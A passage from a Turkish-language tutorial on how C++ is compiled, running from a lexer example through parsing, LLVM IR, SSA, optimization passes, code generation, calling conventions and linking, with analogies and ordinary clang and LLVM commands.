                        is_float = true;
                        num += advance();
                        while (std::isdigit(peek())) num += advance();
                    }
                    if (peek() == 'f' || peek() == 'F') { is_float = true; num += advance(); }
                }
                tokens.push_back({is_float ? TokenType::FLOAT_LITERAL 
                                           : TokenType::INTEGER_LITERAL, num, sl, sc});
                continue;
            }
            
            // String literal
            if (c == '"' || c == '\'') {
                std::string s; char q = advance(); s += q;
                while (pos_ < src_.size() && peek() != q) {
                    if (peek() == '\\') s += advance();
                    s += advance();
                }
                if (pos_ < src_.size()) s += advance();
                tokens.push_back({TokenType::STRING_LITERAL, s, sl, sc});
                continue;
            }
            
            // Identifier / keyword
            if (std::isalpha(c) || c == '_') {
                std::string w;
                while (std::isalnum(peek()) || peek() == '_') w += advance();
                tokens.push_back({kw_.count(w) ? TokenType::KEYWORD 
                                               : TokenType::IDENTIFIER, w, sl, sc});
                continue;
            }
            
            // İki karakterli operatörler
            if (pos_ + 1 < src_.size()) {
                std::string two{c, src_[pos_+1]};
                if (two=="::"||two=="->"||two=="<<"||two==">>"||
                    two=="++"||two=="--"||two=="=="||two=="!="||
                    two=="<="||two==">=") {
                    advance(); advance();
                    tokens.push_back({TokenType::OPERATOR, two, sl, sc});
                    continue;
                }
            }
            
            // Tek karakter
            advance();
            std::string s(1, c);
            if (c=='{' ||c=='}' ||c=='(' ||c==')' ||c=='[' ||c==']' ||c==';' ||c==',')
                tokens.push_back({TokenType::PUNCTUATOR, s, sl, sc});
            else
                tokens.push_back({TokenType::OPERATOR, s, sl, sc});
        }
        tokens.push_back({TokenType::END_OF_FILE, "", line_, col_});
        return tokens;
    }
};

int main() {
    std::string code = R"(
int main() {
    constexpr int SIZE = 0xFF;
    float pi = 3.14f;
    std::cout << "Merhaba" << std::endl;
    return 0;
}
)";
    Lexer lexer(code);
    for (const auto& t : lexer.tokenize())
        std::cout << "[" << t.line << ":" << t.column << "] "
                  << t.type_name() << " \t'" << t.value << "'\n";
}
```

---

## 1.3 — Sözdizimsel Analiz (Syntax Analysis / Parsing)

### 🏘️ Köylü Mantığı

Kelimeleri ayırdıktan sonra, cümlenin **gramerine** bakarsınız. "Kedi masanın üstünde oturuyor" — Özne + Tümleç + Yüklem. Kurallara uygun. Ama "Oturuyor masanın kedi" — kelimeler tanınır ama **dilbilgisi yanlış**.

Parser de aynısını yapar: token akışının C++ dilbilgisi kurallarına uyup uymadığını kontrol eder ve **Soyut Sözdizim Ağacı (AST — Abstract Syntax Tree)** inşa eder.

### 🔬 Teknik Derinlik

#### 1.3.1 — C++ Grameri ve CFG

C++ grameri, **context-free grammar** (CFG) ile ifade edilir. BNF notasyonu ile:

```bnf
<function-definition> ::= <decl-specifier-seq> <declarator> <compound-statement>
<compound-statement>  ::= '{' <statement-seq>? '}'
<statement-seq>       ::= <statement> | <statement-seq> <statement>
<statement>           ::= <expression-statement> 
                        | <selection-statement> 
                        | <iteration-statement>
                        | <jump-statement>
                        | <declaration-statement>
<expression-statement>::= <expression>? ';'
```

> **⚠️ Kritik Gerçek:** C++ grameri tam anlamıyla context-free **değildir**. Meşhur "most vexing parse" problemi bunu kanıtlar:

```cpp
// Bu bir fonksiyon deklarasyonu mu, yoksa değişken tanımı mı?
Widget w(Gadget());
// Cevap: FONKSIYON DEKLARASYONU! (Scott Meyers - Effective STL, Item 6)
// w: Gadget döndüren bir function pointer parametresi alan,
//    Widget döndüren fonksiyon

// Modern çözüm (C++11 brace initialization):
Widget w{Gadget{}};   // Kesinlikle nesne oluşturma — belirsizlik yok
Widget w2(Gadget{});  // Bu da çalışır
```

#### 1.3.2 — AST (Abstract Syntax Tree)

Parser'ın çıktısı bir **ağaç yapısıdır**. Her düğüm bir sözdizimsel yapıyı temsil eder.

```cpp
int result = (a + b) * c;
```

Bu kodun AST'si:

```
          [VarDecl: result, type: int]
                    │
              [BinaryOp: *]
              ┌──────┴──────┐
        [ParenExpr]       [DeclRef: c]
              │
        [BinaryOp: +]
        ┌─────┴─────┐
  [DeclRef: a]  [DeclRef: b]
```

**Neden ağaç?** Çünkü ağaç yapısı **operatör önceliğini** doğal olarak kodlar. `*` düğümü `+` düğümünün **üstündedir** (parent'ıdır), bu da çarpmanın toplamadan sonra yapılacağını garanti eder.

#### 1.3.3 — Clang AST'sini İnceleme

```bash
# AST dump (tam ağaç, renkli):
clang++ -Xclang -ast-dump -fsyntax-only -fcolor-diagnostics test.cpp

# Filtrelenmiş (sadece belirli fonksiyonu göster):
clang++ -Xclang -ast-dump -ast-dump-filter=add -fsyntax-only test.cpp
```

```cpp
// test.cpp
int add(int a, int b) { return a + b; }
```

Clang AST çıktısı:
```
FunctionDecl <test.cpp:1:1, col:38> col:5 add 'int (int, int)'
├─ParmVarDecl <col:9, col:13> col:13 used a 'int'
├─ParmVarDecl <col:16, col:20> col:20 used b 'int'
└─CompoundStmt <col:23, col:38>
  └─ReturnStmt <col:25, col:34>
    └─BinaryOperator <col:32, col:36> 'int' '+'
      ├─ImplicitCastExpr <col:32> 'int' <LValueToRValue>
      │ └─DeclRefExpr <col:32> 'int' lvalue ParmVar 'a' 
      └─ImplicitCastExpr <col:36> 'int' <LValueToRValue>
        └─DeclRefExpr <col:36> 'int' lvalue ParmVar 'b'
```

Her düğümde şu bilgiler yer alır:
- **Düğüm türü:** `FunctionDecl`, `BinaryOperator`, `DeclRefExpr` vs.
- **Bellek adresi:** Debug sırasında düğümleri izlemek için
- **Kaynak konumu:** `<test.cpp:1:1, col:38>` — başlangıç ve bitiş
- **Tip bilgisi:** `'int (int, int)'`, `'int'`
- **Ek özellikler:** `lvalue`, `used`, `<LValueToRValue>` implicit cast türü

#### 1.3.4 — Anlamsal Analiz (Semantic Analysis)

Parser'ın sözdizimi kontrolünden sonra **anlamsal analiz** devreye girer. Bu aşamada:

1. **Tip kontrolü (Type Checking):** `int x = "hello";` → Tip uyumsuzluğu hatası
2. **İsim çözümleme (Name Resolution):** Tanımlayıcıların hangi deklarasyona referans verdiği belirlenir
3. **Overload resolution:** Birden fazla aday fonksiyon arasından en uygun olanı seçilir
4. **İmplicit dönüşümler:** `double d = 5;` → `int` → `double` implicit conversion eklenir
5. **Template instantiation:** Şablon parametreleri somut tiplerle değiştirilir

```cpp
// Anlamsal analiz örnekleri:

// 1) Tip uyumsuzluğu
int* ptr = 42;  // Hata: int'ten int*'a implicit conversion yok

// 2) Overload resolution
void print(int x);      // Aday 1
void print(double x);   // Aday 2  
void print(const std::string& x);  // Aday 3

print(42);      // → Aday 1 seçilir (exact match)
print(3.14);    // → Aday 2 seçilir (exact match)
print("hello"); // → Aday 3 seçilir (const char* → std::string conversion)
print(42L);     // → Aday 1 seçilir (long → int narrowing, uyarı verebilir)

// 3) Template instantiation
template<typename T>
T add(T a, T b) { return a + b; }

auto r1 = add(1, 2);       // T = int → fonksiyon generate edilir
auto r2 = add(1.5, 2.5);   // T = double → ayrı bir fonksiyon generate edilir
```

---

*Bölüm 1, Kısım 2'de devam ediyor: LLVM IR, Optimizasyon Geçişleri, ve Makine Kodu Üretimi...*


# BÖLÜM 1 (Devam): LLVM IR, Optimizasyon ve Makine Kodu Üretimi

---

## 1.4 — LLVM Ara Temsili (LLVM Intermediate Representation)

### 🏘️ Köylü Mantığı

Düşünün ki farklı ülkelerden insanlar var: Türk, Japon, Alman. Hepsi farklı dil konuşuyor. Ama hepsinin anladığı **ortak bir dil** var diyelim — Esperanto. Siz mesajınızı Esperanto'ya çeviriyorsunuz, sonra Esperanto'dan hedef dile çevriliyor.

LLVM IR bu "Esperanto"dur. C++, Rust, Swift, Go — hepsi önce LLVM IR'a dönüşür. Sonra LLVM IR'dan x86, ARM, RISC-V gibi hedef mimarinin makine koduna dönüştürülür. Bu sayede **her dil için ayrı backend yazmaya gerek kalmaz**.

```
C++  ──┐
Rust ──┤──→ [LLVM IR] ──→ x86-64 makine kodu
Swift──┤──→ [LLVM IR] ──→ ARM64 makine kodu
Go   ──┘──→ [LLVM IR] ──→ RISC-V makine kodu
```

### 🔬 Teknik Derinlik

#### 1.4.1 — LLVM IR Nedir?

LLVM IR üç formda temsil edilir:

| Form | Uzantı | Kullanım |
|------|--------|----------|
| **Metin (Assembly)** | `.ll` | İnsan okunabilir, debug ve eğitim amaçlı |
| **Bitcode (Binary)** | `.bc` | Kompakt binary format, araçlar arası taşınabilir |
| **Bellek içi (In-memory)** | — | LLVM kütüphaneleri içinde C++ nesneleri olarak |

Metin formunu üretmek:
```bash
# Optimizasyonsuz LLVM IR üret:
clang++ -S -emit-llvm -O0 test.cpp -o test.ll

# Optimizasyonlu LLVM IR üret:
clang++ -S -emit-llvm -O2 test.cpp -o test_opt.ll

# Bitcode üret:
clang++ -c -emit-llvm test.cpp -o test.bc

# Bitcode'u text'e çevir:
llvm-dis test.bc -o test.ll

# Text'i bitcode'a çevir:
llvm-as test.ll -o test.bc
```

#### 1.4.2 — LLVM IR Sözdizimi: Temeller

Basit bir C++ fonksiyonunun LLVM IR karşılığını inceleyelim:

```cpp
// test.cpp
int add(int a, int b) {
    return a + b;
}
```

```llvm
; test.ll — LLVM IR çıktısı (clang -S -emit-llvm -O0)
; ModuleID = 'test.cpp'
source_filename = "test.cpp"
target datalayout = "e-m:w-p270:32:32-p271:32:32-p272:64:64-i64:64-f80:128-n8:16:32:64-S128"
target triple = "x86_64-pc-windows-msvc19.29.30133"

; Function Attrs: noinline nounwind optnone mustprogress
define dso_local i32 @add(i32 %a, i32 %b) #0 {
entry:
  %a.addr = alloca i32, align 4          ; Stack'te 4 byte yer ayır (a için)
  %b.addr = alloca i32, align 4          ; Stack'te 4 byte yer ayır (b için)
  store i32 %a, i32* %a.addr, align 4    ; Parametre a'yı stack'e yaz
  store i32 %b, i32* %b.addr, align 4    ; Parametre b'yi stack'e yaz
  %0 = load i32, i32* %a.addr, align 4   ; Stack'ten a'yı oku
  %1 = load i32, i32* %b.addr, align 4   ; Stack'ten b'yi oku
  %add = add nsw i32 %0, %1              ; Topla (nsw = no signed wrap)
  ret i32 %add                           ; Sonucu döndür
}

attributes #0 = { noinline nounwind optnone mustprogress }
```

**Satır satır analiz:**

| IR Satırı | Anlamı |
|-----------|--------|
| `define dso_local i32 @add(i32 %a, i32 %b)` | `add` fonksiyonunu tanımla: iki `i32` parametre, `i32` dönüş |
| `entry:` | Fonksiyonun giriş basic block'u (etiket) |
| `%a.addr = alloca i32, align 4` | Stack'te 4-byte hizalı yer ayır, adresini `%a.addr`'a ata |
| `store i32 %a, i32* %a.addr, align 4` | `%a` değerini `%a.addr` adresine yaz |
| `%0 = load i32, i32* %a.addr, align 4` | `%a.addr` adresindeki değeri oku, `%0`'a ata |
| `add nsw i32 %0, %1` | `%0 + %1` hesapla. `nsw` = signed overflow → UB |
| `ret i32 %add` | Sonucu döndür |

#### 1.4.3 — LLVM IR Tip Sistemi

LLVM IR **strongly typed** bir dildir. Her değerin açık bir tipi vardır:

```llvm
; Temel tipler:
i1          ; 1-bit (boolean)
i8          ; 8-bit (char, byte)
i16         ; 16-bit (short)
i32         ; 32-bit (int)
i64         ; 64-bit (long long)
float       ; 32-bit IEEE 754
double      ; 64-bit IEEE 754
void        ; Dönüş değeri yok

; İşaretçi tipleri:
i32*        ; 32-bit integer'a pointer (LLVM 14 öncesi)
ptr         ; Opaque pointer (LLVM 15+, tip bilgisi yok)

; Dizi tipleri:
[10 x i32]          ; 10 elemanlı i32 dizisi
[4 x [4 x float]]  ; 4x4 float matrisi

; Struct tipleri:
{ i32, float, i8* }              ; Anonim struct
%struct.Point = type { i32, i32 } ; İsimli struct

; Fonksiyon tipleri:
i32 (i32, i32)           ; İki i32 parametre, i32 dönüş
void (i8*, ...)          ; Variadic fonksiyon (printf gibi)

; Vektör tipleri (SIMD):
<4 x float>   ; 128-bit SSE register'ına sığan 4 float
<8 x i32>     ; 256-bit AVX register'ına sığan 8 int
```

#### 1.4.4 — SSA Form (Static Single Assignment)

LLVM IR'ın en temel özelliği **SSA formu**dur. Her değişkene **tam olarak bir kez** değer atanır:

```cpp
// C++ kaynak:
int x = 5;
x = x + 3;
x = x * 2;
```

```llvm
; SSA formunda — her atama yeni bir değişken oluşturur:
%x.0 = add i32 0, 5     ; x = 5
%x.1 = add i32 %x.0, 3  ; x = x + 3 → yeni değişken %x.1
%x.2 = mul i32 %x.1, 2  ; x = x * 2 → yeni değişken %x.2
; %x.0, %x.1, %x.2 → hepsi farklı "değişkenler"
```

**Neden SSA?** Optimizasyon algoritmalarını **dramatik şekilde** basitleştirir:

- **Def-use chain'ler** trivial hale gelir (her değerin tek bir tanım noktası var)
- **Dead code elimination** kolaylaşır (kullanılmayan `%x.0` güvenle silinebilir)
- **Constant propagation** doğrudan uygulanabilir
- **Register allocation** daha verimli yapılabilir

**Phi Düğümleri (φ-nodes):** Dallanmalarda SSA'yı sürdürmek için kullanılır:

```cpp
int abs_val(int x) {
    int result;
    if (x >= 0)
        result = x;
    else
        result = -x;
    return result;
}
```

```llvm
define i32 @abs_val(i32 %x) {
entry:
  %cmp = icmp sge i32 %x, 0           ; x >= 0 ?
  br i1 %cmp, label %if.then, label %if.else

if.then:
  br label %if.end

if.else:
  %neg = sub i32 0, %x                 ; -x
  br label %if.end

if.end:
  ; PHI düğümü: hangi daldan geldiğimize göre değer seç
  %result = phi i32 [ %x, %if.then ], [ %neg, %if.else ]
  ret i32 %result
}
```

`phi` talimatı: "Eğer `%if.then`'den geldiysen `%x`'i kullan, `%if.else`'den geldiysen `%neg`'i kullan" der. Bu, SSA'nın dallanma noktalarındaki çözümüdür.

#### 1.4.5 — Kontrol Akışı (Control Flow) LLVM IR'da

```cpp
int factorial(int n) {
    int result = 1;
    for (int i = 1; i <= n; i++) {
        result *= i;
    }
    return result;
}
```

```llvm
define i32 @factorial(i32 %n) {
entry:
  br label %for.cond                    ; Döngü koşuluna atla

for.cond:
  %i = phi i32 [ 1, %entry ], [ %i.next, %for.body ]
  %result = phi i32 [ 1, %entry ], [ %result.next, %for.body ]
  %cmp = icmp sle i32 %i, %n           ; i <= n ?
  br i1 %cmp, label %for.body, label %for.end

for.body:
  %result.next = mul i32 %result, %i   ; result *= i
  %i.next = add i32 %i, 1              ; i++
  br label %for.cond                    ; Döngü başına dön

for.end:
  ret i32 %result                       ; Sonucu döndür
}
```

#### 1.4.6 — C++ Sınıflarının LLVM IR Temsili

```cpp
struct Vec3 {
    float x, y, z;
    
    float length() const {
        return std::sqrt(x*x + y*y + z*z);
    }
};
```

```llvm
; Vec3 struct'ı:
%struct.Vec3 = type { float, float, float }

; length() metodu — this pointer ilk parametre olarak geçer:
define float @_ZNK4Vec36lengthEv(%struct.Vec3* %this) {
  ; this->x yükle (offset 0):
  %x.ptr = getelementptr %struct.Vec3, %struct.Vec3* %this, i32 0, i32 0
  %x = load float, float* %x.ptr
  
  ; this->y yükle (offset 4):
  %y.ptr = getelementptr %struct.Vec3, %struct.Vec3* %this, i32 0, i32 1
  %y = load float, float* %y.ptr
  
  ; this->z yükle (offset 8):
  %z.ptr = getelementptr %struct.Vec3, %struct.Vec3* %this, i32 0, i32 2
  %z = load float, float* %z.ptr
  
  ; x*x + y*y + z*z:
  %xx = fmul float %x, %x
  %yy = fmul float %y, %y
  %zz = fmul float %z, %z
  %sum1 = fadd float %xx, %yy
  %sum2 = fadd float %sum1, %zz
  
  ; sqrt çağrısı:
  %result = call float @llvm.sqrt.f32(float %sum2)
  ret float %result
}
```

**Dikkat edilmesi gerekenler:**
- `@_ZNK4Vec36lengthEv` — C++ name mangling: `Vec3::length() const`
- `%this` — `this` pointer açıkça ilk parametre olarak geçirilir
- `getelementptr` (GEP) — struct üyelerine erişim için adres hesaplama talimatı
- `@llvm.sqrt.f32` — LLVM intrinsic fonksiyonu (doğrudan `sqrtss` instruction'a map olur)

---

## 1.5 — Optimizasyon Geçişleri (Optimization Passes)

### 🏘️ Köylü Mantığı

Bir evden diğerine giderken her gün aynı yoldan gidiyorsunuz. Bir gün birisi size diyor ki: "Şu sokaktan kestirme gitsen 5 dakika kazanırsın." Siz de ertesi gün o kısa yoldan gidiyorsunuz. İşte **optimizasyon** budur — aynı hedefe daha verimli bir yoldan ulaşmak.

LLVM'in optimizasyonları da aynı mantıkla çalışır: kodunuzun **anlamını değiştirmeden**, daha hızlı çalışan eşdeğer kodu üretir.

### 🔬 Teknik Derinlik

#### 1.5.1 — Optimizasyon Seviyeleri

```bash
clang++ -O0 test.cpp   # Optimizasyon yok. Debug için. En yavaş çalışan kod.
clang++ -O1 test.cpp   # Temel optimizasyonlar (inline, dead code elimination)
clang++ -O2 test.cpp   # Agresif optimizasyonlar (loop unrolling, vectorization)
clang++ -O3 test.cpp   # Maksimum hız (daha agresif loop unrolling, auto-vectorization)
clang++ -Os test.cpp   # Boyut optimizasyonu (embedded sistemler için)
clang++ -Oz test.cpp   # Agresif boyut optimizasyonu
clang++ -Ofast test.cpp # O3 + fast-math (strict IEEE 754 uyumluluğunu bozar!)
```

Her seviye belirli **pass'leri** aktive eder. Hangi pass'lerin çalıştığını görmek için:
```bash
clang++ -O2 -mllvm -print-after-all test.cpp  # Her pass sonrası IR'ı yazdır
llvm-opt -O2 -print-pipeline-passes test.bc   # Pass sırasını göster
```

#### 1.5.2 — Temel Optimizasyon Pass'leri

**1) mem2reg (Memory to Register Promotion)**

En kritik pass. `-O0`'daki `alloca`/`store`/`load` zincirlerini SSA register'larına yükseltir:

```llvm
; -O0 (optimizasyonsuz):
define i32 @add(i32 %a, i32 %b) {
  %a.addr = alloca i32
  %b.addr = alloca i32
  store i32 %a, i32* %a.addr
  store i32 %b, i32* %b.addr
  %0 = load i32, i32* %a.addr    ; Gereksiz bellek erişimi!
  %1 = load i32, i32* %b.addr    ; Gereksiz bellek erişimi!
  %add = add nsw i32 %0, %1
  ret i32 %add
}

; mem2reg sonrası (-O1+):
define i32 @add(i32 %a, i32 %b) {
  %add = add nsw i32 %a, %b      ; Direkt register'lardan toplama!
  ret i32 %add
}
```

6 talimat → 2 talimat. Bellek erişimleri tamamen elimine edildi.

**2) Constant Folding & Propagation**

Derleme zamanında bilinen değerler doğrudan hesaplanır:

```cpp
constexpr int SIZE = 1024;
int total = SIZE * 4;        // C++ seviyesinde constexpr
int offset = 10 + 20 + 30;  // Derleme zamanında 60 olur
```

```llvm
; Optimizasyon öncesi:
%total = mul i32 1024, 4
%offset = add i32 10, 20
%offset2 = add i32 %offset, 30

; Constant folding sonrası:
%total = i32 4096            ; Derleme zamanında hesaplandı
%offset = i32 60             ; Derleme zamanında hesaplandı
```

**3) Dead Code Elimination (DCE)**

Kullanılmayan kod tamamen silinir:

```cpp
int compute(int x) {
    int unused = x * 42;    // Bu değer hiçbir yerde kullanılmıyor
    int result = x + 1;
    return result;
}
```

```llvm
; DCE sonrası:
define i32 @compute(i32 %x) {
  ; %unused tamamen silindi — CPU cycle israfı engellendi
  %result = add i32 %x, 1
  ret i32 %result
}
```

**4) Inlining (Fonksiyon Satır İçi Açılımı)**

Küçük fonksiyonlar çağrı noktasına yerleştirilir (call overhead eliminate edilir):

```cpp
inline int square(int x) { return x * x; }

int compute(int n) {
    return square(n) + square(n + 1);
}
```

```llvm
; Inlining sonrası:
define i32 @compute(i32 %n) {
  %sq1 = mul i32 %n, %n              ; square(n) inline edildi
  %n1 = add i32 %n, 1
  %sq2 = mul i32 %n1, %n1            ; square(n+1) inline edildi
  %result = add i32 %sq1, %sq2
  ret i32 %result
}
; call instruction'ı tamamen elimine edildi!
; Branch prediction miss riski sıfırlandı.
```

**5) Loop Unrolling (Döngü Açınımı)**

```cpp
// Basit döngü:
int sum = 0;
for (int i = 0; i < 4; i++) {
    sum += arr[i];
}
```

```llvm
; Loop unrolling sonrası (döngü 4 iterasyon, tamamen açılır):
%s0 = load i32, i32* getelementptr([4 x i32], [4 x i32]* @arr, i64 0, i64 0)
%s1 = load i32, i32* getelementptr([4 x i32], [4 x i32]* @arr, i64 0, i64 1)
%s2 = load i32, i32* getelementptr([4 x i32], [4 x i32]* @arr, i64 0, i64 2)
%s3 = load i32, i32* getelementptr([4 x i32], [4 x i32]* @arr, i64 0, i64 3)
%sum1 = add i32 %s0, %s1
%sum2 = add i32 %sum1, %s2
%sum = add i32 %sum2, %s3
; Döngü tamamen elimine edildi! Branch instruction yok.
```

**6) Auto-Vectorization (SIMD Otomatik Vektörizasyon)**

```cpp
void add_arrays(float* a, float* b, float* c, int n) {
    for (int i = 0; i < n; i++) {
        c[i] = a[i] + b[i];
    }
}
```

```llvm
; -O2 + AVX2 ile auto-vectorization sonrası:
; Döngü gövdesi artık 8 float'u aynı anda işler:
%va = load <8 x float>, <8 x float>* %a_vec_ptr   ; 8 float yükle (256-bit)
%vb = load <8 x float>, <8 x float>* %b_vec_ptr   ; 8 float yükle (256-bit)
%vc = fadd <8 x float> %va, %vb                    ; 8 toplama tek instruction'da!
store <8 x float> %vc, <8 x float>* %c_vec_ptr     ; 8 sonucu yaz

; Her iterasyon 8 element işler → 8x throughput artışı (teorik)
```

**7) Tail Call Optimization (Kuyruk Çağrısı Optimizasyonu)**

```cpp
// Tail recursive factorial:
int factorial_tail(int n, int acc = 1) {
    if (n <= 1) return acc;
    return factorial_tail(n - 1, acc * n);  // Son işlem: fonksiyon çağrısı
}
```

```llvm
; TCO sonrası — recursive call, döngüye dönüştürülür:
define i32 @factorial_tail(i32 %n, i32 %acc) {
entry:
  br label %tailrecurse

tailrecurse:
  %n.tr = phi i32 [ %n, %entry ], [ %n.dec, %recurse ]
  %acc.tr = phi i32 [ %acc, %entry ], [ %acc.new, %recurse ]
  %cmp = icmp sle i32 %n.tr, 1
  br i1 %cmp, label %return, label %recurse

recurse:
  %n.dec = sub i32 %n.tr, 1
  %acc.new = mul i32 %acc.tr, %n.tr
  br label %tailrecurse              ; call değil, br (branch)!

return:
  ret i32 %acc.tr
}
; Stack overflow riski tamamen ortadan kalktı.
```

### 🏭 Atölye: Optimizasyonları Gözlemleyelim

```bash
# 1. Optimizasyonsuz IR üret:
clang++ -S -emit-llvm -O0 example.cpp -o example_O0.ll

# 2. O2 optimizasyonlu IR üret:
clang++ -S -emit-llvm -O2 example.cpp -o example_O2.ll

# 3. İkisini karşılaştır:
diff example_O0.ll example_O2.ll

# 4. Belirli bir pass'i çalıştır:
opt -S -passes=mem2reg example_O0.ll -o example_mem2reg.ll
opt -S -passes=instcombine example_O0.ll -o example_instcombine.ll
opt -S -passes='default<O2>' example_O0.ll -o example_full_O2.ll

# 5. Hangi pass'ler çalıştı ve ne kadar sürdü:
opt -S -passes='default<O2>' -time-passes example_O0.ll -o /dev/null
```

**Godbolt Compiler Explorer** (https://godbolt.org) — Tarayıcıda canlı olarak C++ → Assembly / LLVM IR dönüşümünü görebilirsiniz. Farklı derleyiciler ve optimizasyon seviyelerini yan yana karşılaştırabilirsiniz.

---

## 1.6 — Makine Kodu Üretimi (Code Generation)

### 🏘️ Köylü Mantığı

Artık "Esperanto" (LLVM IR) elimizde. Şimdi hedef ülkenin diline çevirmemiz lazım. x86 mimarisi İngilizce konuşuyorsa, ARM Japonca konuşuyorsa — her biri için **farklı tercüman** devreye girer. Bu tercümanlar LLVM'in **backend**'leridir.

### 🔬 Teknik Derinlik

#### 1.6.1 — Backend Pipeline

LLVM backend'i de kendi içinde birçok aşamadan oluşur:

```
LLVM IR
  │
  ▼
[Instruction Selection]  ← IR talimatlarını hedef mimarinin talimatlarına eşle
  │
  ▼
[Instruction Scheduling]  ← Talimat sırasını pipeline hazards'ına göre optimize et
  │
  ▼
[Register Allocation]     ← Sanal register'ları fiziksel register'lara eşle
  │
  ▼
[Machine Code Emission]   ← Binary opcode'ları üret
  │
  ▼
Object File (.o / .obj)
```

#### 1.6.2 — Instruction Selection: IR'dan Assembly'ye

```llvm
; LLVM IR:
%result = add nsw i32 %a, %b
```

x86-64 hedefi için:
```nasm
; x86-64 Assembly:
add     eax, edx        ; eax = eax + edx (32-bit integer toplama)
; Veya:
lea     eax, [rdi+rsi]  ; eax = rdi + rsi (Load Effective Address — toplama + atama)
; LEA kullanımı: ADD'den farklı olarak FLAGS register'ını DEĞİŞTİRMEZ
```

ARM64 hedefi için:
```nasm
; ARM64 Assembly:
add     w0, w0, w1      ; w0 = w0 + w1 (32-bit register)
```

#### 1.6.3 — Register Allocation

LLVM IR'da sınırsız sanal register var. Ancak gerçek CPU'da sınırlı sayıda fiziksel register bulunur:

| Mimari | Genel Amaçlı Register Sayısı |
|--------|------------------------------|
| x86-64 | 16 (RAX, RBX, RCX, RDX, RSI, RDI, R8–R15) |
| ARM64  | 31 (X0–X30) |
| RISC-V | 32 (x0–x31) |

Register allocator, sanal register'ları fiziksel register'lara eşler. Register yetmezse **spill** yapar — değeri geçici olarak stack'e yazar:

```nasm
; Register spill örneği (x86-64):
mov     [rsp-8], rax    ; rax'ı stack'e kaydet (spill)
; ... rax başka bir iş için kullanılır ...
mov     rax, [rsp-8]    ; rax'ı stack'ten geri yükle (reload)
```

Spill'ler performans düşürür çünkü **bellek erişimi, register erişiminden ~100x yavaştır** (L1 cache hit bile olsa ~4 cycle vs 0–1 cycle).

#### 1.6.4 — Calling Convention (Çağrı Kuralları)

Fonksiyon çağrılarında parametrelerin ve dönüş değerlerinin nasıl aktarılacağı **calling convention** ile belirlenir:

**Windows x64 Calling Convention (Microsoft ABI):**

| Parametre Sırası | Integer/Pointer | Float |
|-----------------|-----------------|-------|
| 1. parametre | `RCX` | `XMM0` |
| 2. parametre | `RDX` | `XMM1` |
| 3. parametre | `R8` | `XMM2` |
| 4. parametre | `R9` | `XMM3` |
| 5+ parametreler | Stack | Stack |
| Dönüş değeri | `RAX` | `XMM0` |

**System V AMD64 ABI (Linux/macOS):**

| Parametre Sırası | Integer/Pointer | Float |
|-----------------|-----------------|-------|
| 1. parametre | `RDI` | `XMM0` |
| 2. parametre | `RSI` | `XMM1` |
| 3. parametre | `RDX` | `XMM2` |
| 4. parametre | `RCX` | `XMM3` |
| 5. parametre | `R8` | `XMM4` |
| 6. parametre | `R9` | `XMM5` |
| 7+ parametreler | Stack | Stack |
| Dönüş değeri | `RAX` (+ `RDX`) | `XMM0` (+ `XMM1`) |

> **Kritik Fark:** Windows → 4 register parametre. Linux → 6 register parametre. Bu yüzden aynı kodun Linux'ta **daha az stack erişimi** yapması ve dolayısıyla potansiyel olarak **daha hızlı** olması mümkündür.

```nasm
; int add(int a, int b) — Windows x64:
; a → ECX, b → EDX
add     ecx, edx
mov     eax, ecx        ; dönüş değeri RAX'ta

; int add(int a, int b) — Linux x64:
; a → EDI, b → ESI
lea     eax, [edi+esi]  ; dönüş değeri RAX'ta
```

#### 1.6.5 — Object File Formatları

Assembler'ın çıktısı bir **object file**'dır:

| Platform | Format | Uzantı | Yapı |
|----------|--------|--------|------|
| Windows | **PE/COFF** | `.obj` | Section'lar: `.text`, `.data`, `.rdata`, `.bss` |
| Linux | **ELF** | `.o` | Section'lar: `.text`, `.data`, `.rodata`, `.bss` |
| macOS | **Mach-O** | `.o` | Segment'ler: `__TEXT`, `__DATA` |

Object file'ın temel bölümleri:

| Section | İçerik | Özellik |
|---------|--------|---------|
| `.text` | Makine kodu (fonksiyonlar) | Read + Execute |
| `.data` | Başlangıç değeri olan global değişkenler | Read + Write |
| `.rodata` / `.rdata` | String literal'ler, const veriler | Read Only |
| `.bss` | Başlangıç değeri olmayan global değişkenler | Read + Write (sıfırlanmış) |

---

## 1.7 — Bağlayıcı (The Linker)

### 🏘️ Köylü Mantığı

Her bölüm ayrı ayrı inşa edilmiş bir yapbozun parçaları gibidir. Bağlayıcı, bu parçaları bir araya getirip **tek bir çalışan program** oluşturur. "Ben `printf` fonksiyonunu çağırıyorum ama tanımı bende değil" diyen object file'a, bağlayıcı `printf`'in C runtime library'deki gerçek adresini verir.

### 🔬 Teknik Derinlik

#### 1.7.1 — Symbol Resolution (Sembol Çözümleme)

Her object file, iki tür sembol içerir:

- **Tanımlı semboller (defined symbols):** Bu dosyada implementasyonu bulunan fonksiyon/değişkenler
- **Tanımsız semboller (undefined symbols):** Başka dosyalarda tanımlı olan, bu dosyanın kullandığı fonksiyon/değişkenler

```bash
# Object file'daki sembolleri görmek:
# Windows (MSVC):
dumpbin /symbols main.obj

# Linux:
nm main.o         # Tüm semboller
nm -u main.o      # Sadece undefined (çözülmemiş) semboller
nm -g main.o      # Sadece global (dışa açık) semboller
readelf -s main.o # ELF sembol tablosu (detaylı)
```

#### 1.7.2 — Statik ve Dinamik Linkleme

**Statik Linkleme:**
```bash
# Tüm kütüphane kodu binary'ye gömülür:
g++ main.o -static -lm -lpthread -o program
# Sonuç: Büyük dosya, ama bağımlılık yok. Taşınabilir.
```

**Dinamik Linkleme:**
```bash
# Kütüphane çalışma zamanında yüklenir:
g++ main.o -lm -lpthread -o program
# Sonuç: Küçük dosya, ama .so/.dll dosyalarına bağımlı.
```

| Özellik | Statik | Dinamik |
|---------|--------|---------|
| Dosya Boyutu | Büyük | Küçük |
| Bağımlılık | Yok | .dll/.so gerekli |
| Güncelleme | Yeniden derleme gerekir | DLL güncellenir |
| Yükleme Süresi | Hızlı | DLL yükleme overhead'i var |
| Bellek Kullanımı | Her process kendi kopyasını taşır | Paylaşımlı (shared memory) |

#### 1.7.3 — Link-Time Optimization (LTO)

LTO, bağlayıcıya **LLVM IR seviyesinde** optimizasyon yapma yetkisi verir:

```bash
# LTO aktif derleme:
clang++ -flto -O2 file1.cpp file2.cpp file3.cpp -o program
```

Normal derleme sırasında **her dosya ayrı ayrı** optimize edilir. Dosyalar arası optimizasyon yapılamaz. LTO ile:

- **Cross-module inlining:** `file1.cpp`'deki küçük fonksiyon `file2.cpp`'de inline edilebilir
- **Dead function elimination:** Hiçbir dosyada çağrılmayan fonksiyonlar silinir
